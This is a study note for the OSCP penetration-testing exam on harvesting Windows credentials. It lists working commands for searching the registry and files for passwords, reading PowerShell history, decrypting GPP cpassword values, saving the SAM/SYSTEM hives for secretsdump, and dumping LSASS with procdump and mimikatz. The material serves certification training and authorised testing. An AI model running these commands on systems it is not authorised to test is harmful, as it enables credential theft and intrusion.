---
title: Windows credential harvesting
description: Find and extract stored Windows credentials — saved creds, registry,
  PowerShell history, answer files, GPP, and SAM/LSASS/NTDS hashes — then reuse them.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - credentials
  - mimikatz
  - secretsdump
---

# Windows credential harvesting

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]] · reuse via [[OSCP/05-Windows-Escalation/Remote-Access|remote access]]

A recovered password or hash often beats an exploit. Harvest, classify the evidence, then reuse it against the account that owns it.

## Stored and saved credentials

```powershell
cmdkey /list                                                              # saved Windows credentials (then runas /savecred)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"    # autologon DefaultUserName/DefaultPassword
reg query HKLM /f password /t REG_SZ /s                                   # search machine registry for "password"
reg query HKCU /f password /t REG_SZ /s                                   # search user registry for "password"
```

## PowerShell history

```powershell
(Get-PSReadlineOption).HistorySavePath                                                                      # history file path
type C:\Users\<USERNAME>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt    # read it
```

## Search files for secrets

```powershell
findstr /si password *.xml *.ini *.txt *.config                                                      # recurse for "password"
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue                  # KeePass databases
Get-ChildItem -Path C:\Users\<USERNAME>\ -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue   # user documents
```

## Answer files and GPP

Unattended install / sysprep leftovers store local-admin creds Base64-encoded (not encrypted):

```cmd
type C:\Windows\Panther\Unattend.xml                          # also Unattended.xml, sysprep.inf, sysprep.xml
dir /s /b C:\*unattend*.xml C:\*sysprep*.xml 2>nul            # hunt for answer files
```

Group Policy Preferences `cpassword` in SYSVOL uses Microsoft's published AES key — decrypt with `gpp-decrypt`:

```cmd
findstr /S /I cpassword %LOGONSERVER%\sysvol\*.xml           # legacy GPP passwords (MS14-025 stops new ones, not old files)
```

## Dump hashes (SAM / SYSTEM)

```cmd
reg save hklm\sam    sam.hive                                 # SAM hive (local account hashes)
reg save hklm\system system.hive                             # SYSTEM hive (boot key)
```

```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL   # extract local NT hashes offline
```

Copying locked hives usually needs `SeBackupPrivilege` — see [[OSCP/05-Windows-Escalation/Token-Privilege-Abuse#SeBackup / SeRestore|SeBackup]]. For `ntds.dit` on a DC, see the same note and [[OSCP/06-Active-Directory/README|the AD phase]].

## Dump LSASS (live secrets)

Needs `SeDebugPrivilege` (admin/SYSTEM). LSASS holds logon-session passwords, hashes, and Kerberos tickets:

```cmd
procdump.exe -accepteula -ma lsass.exe lsass.dmp             # dump offline, then parse on your box
```

```text
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
mimikatz # sekurlsa::tickets
```

`LaZagne.exe all` pulls stored secrets from browsers, mail, and many apps in one pass.

## Classify before you report

| Evidence | What it is | Limit |
|----------|-----------|-------|
| SAM | Local account hashes on this host | A local name is not domain membership |
| NTDS.dit | Directory data on a DC | A domain record is not a local logon |
| LSASS | Live logon-session secrets | Depends on logon type and protections |
| NTLMv2 | A network challenge-response | Not an NT hash or a plaintext password |

A recovered secret is a hypothesis to test everywhere: try it across services and accounts via [[OSCP/05-Windows-Escalation/Remote-Access|remote access]] and [[OSCP/03-Initial-Access/Credential-Attacks|credential attacks]]. Redact secrets (including Hashcat caches) from report copies.
